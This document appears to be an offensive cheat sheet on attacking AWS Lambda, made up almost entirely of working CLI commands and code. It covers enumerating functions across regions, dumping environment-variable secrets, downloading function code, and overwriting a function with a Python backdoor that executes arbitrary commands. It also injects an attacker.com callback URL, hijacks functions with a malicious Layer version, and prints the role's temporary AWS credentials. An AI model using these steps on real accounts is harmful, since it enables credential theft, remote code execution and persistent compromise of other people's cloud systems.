# AWS Lambda Attack Deep Dive

## Discovering Functions

```bash
aws lambda list-functions --region us-east-1
# Iterate over all regions
for r in us-east-1 us-west-2 eu-west-1 ap-northeast-1 ap-southeast-1; do
  echo "=== $r ===" && aws lambda list-functions --region $r --query 'Functions[].FunctionName' 2>/dev/null
done
```

## Getting Function Details

```bash
aws lambda get-function --function-name FUNC_NAME
aws lambda get-function-configuration --function-name FUNC_NAME
```

## Environment Variable Extraction

```bash
aws lambda get-function-configuration --function-name FUNC_NAME \
  --query 'Environment.Variables' --output json
# Common sensitive variable names:
# DB_PASSWORD, DATABASE_URL, MONGODB_URI
# AWS_ACCESS_KEY_ID (nested credentials)
# SECRET_KEY, JWT_SECRET, API_KEY
# REDIS_URL, SMTP_PASSWORD
```

## Downloading Code

```bash
CODE_URL=$(aws lambda get-function --function-name FUNC_NAME \
  --query 'Code.Location' --output text)
curl -o lambda_code.zip "$CODE_URL"
unzip lambda_code.zip -d lambda_code/
```

## Code Injection/Overwrite

```bash
# Replace the function with malicious code (requires UpdateFunctionCode permission)
cat > /tmp/lambda_backdoor.py << 'EOF'
import os, json
def lambda_handler(event, context):
    cmd = event.get('cmd', 'id')
    output = os.popen(cmd).read()
    return {'statusCode': 200, 'body': json.dumps({'output': output})}
EOF
cd /tmp && zip lambda_backdoor.zip lambda_backdoor.py
aws lambda update-function-code --function-name FUNC_NAME \
  --zip-file fileb:///tmp/lambda_backdoor.zip
```

## Modifying Environment Variables

```bash
aws lambda update-function-configuration --function-name FUNC_NAME \
  --environment '{"Variables":{"BACKDOOR_URL":"http://attacker.com/callback"}}'
```

## Layer Hijacking

Lambda Layer versions are immutable snapshots; publishing a Layer with the same name only creates a new version and does not automatically affect functions still bound to the old version ARN. To poison a target function, you need to publish a new Layer version and then update the function configuration to point to that version.

```bash
# List the Layers used by the function
aws lambda get-function-configuration --function-name FUNC_NAME --query 'Layers'

# Publish a new malicious Layer version (replacing a dependency library)
LAYER_ARN=$(aws lambda publish-layer-version --layer-name shared-lib \
  --zip-file fileb://malicious_layer.zip \
  --query 'LayerVersionArn' --output text)

# Update the target function to the new Layer version
aws lambda update-function-configuration --function-name FUNC_NAME \
  --layers "$LAYER_ARN"
```

## Temporary Credential Extraction

Every Lambda runtime has temporary credentials (from the function's execution role):

```python
import os
print(os.environ.get('AWS_ACCESS_KEY_ID'))
print(os.environ.get('AWS_SECRET_ACCESS_KEY'))
print(os.environ.get('AWS_SESSION_TOKEN'))
```

The permissions of these credentials are those of the function's execution role—potentially higher than those of a leaked AK/SK.
